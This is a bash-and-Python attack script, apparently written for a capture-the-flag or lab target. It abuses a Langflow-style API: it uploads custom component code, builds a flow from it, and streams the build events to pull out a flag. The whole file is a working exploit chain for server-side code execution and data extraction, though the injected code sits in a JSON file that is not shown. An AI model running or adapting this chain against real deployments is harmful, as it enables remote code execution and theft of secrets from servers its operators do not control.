#!/usr/bin/env bash
# Route C2: superuser flow build. Builds a node from component_code with
# POST /api/v1/custom_component, creates a flow holding it, starts
# POST /api/v1/build/{flow_id}/flow and reads the SSE events. The flag arrives
# in the end_vertex payload under outputs.out.message.
# Note: this creates a flow in the target database (normal app usage, reversible).
# Usage: ./run_exfil_c2.sh [BASE_URL]
set -u
BASE="${1:-http://127.0.0.1:17860}"
DIR="$(cd "$(dirname "$0")" && pwd)"

python3 - "$BASE" "$DIR/exfil_c2_build_flow.json" <<'PY'
import json, sys, urllib.request, urllib.error

base, spec_path = sys.argv[1], sys.argv[2]
spec = json.load(open(spec_path))

def post(path, body, raw=False, timeout=60):
    req = urllib.request.Request(base + path, data=json.dumps(body).encode(),
                                headers={"Content-Type": "application/json"}, method="POST")
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        data = r.read().decode()
        return r.status, (data if raw else json.loads(data or "{}"))
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()

status, node = post("/api/v1/custom_component", {"code": spec["component_code"]})
print(f"== custom_component ==\nHTTP {status}")
if status != 200:
    print(node); raise SystemExit(1)

node_id = "Exfil-abc12"
flow_data = {
    "nodes": [{"id": node_id, "type": "genericNode", "position": {"x": 0, "y": 0},
               "data": {"id": node_id, "type": "Exfil", "node": node["data"]}}],
    "edges": [], "viewport": {"x": 0, "y": 0, "zoom": 1},
}
status, flow = post("/api/v1/flows/", {"name": spec["flow_name"], "data": flow_data})
print(f"== create flow ==\nHTTP {status} id={flow.get('id') if isinstance(flow, dict) else flow}")
if status not in (200, 201):
    raise SystemExit(1)

status, job = post(f"/api/v1/build/{flow['id']}/flow", {"data": flow_data})
print(f"== build ==\nHTTP {status} {job}")
if status != 200:
    raise SystemExit(1)

req = urllib.request.Request(f"{base}/api/v1/build/{job['job_id']}/events")
with urllib.request.urlopen(req, timeout=90) as r:
    print("== events ==")
    for line in r:
        line = line.decode().rstrip("\n")
        if line.strip():
            print(line)
PY
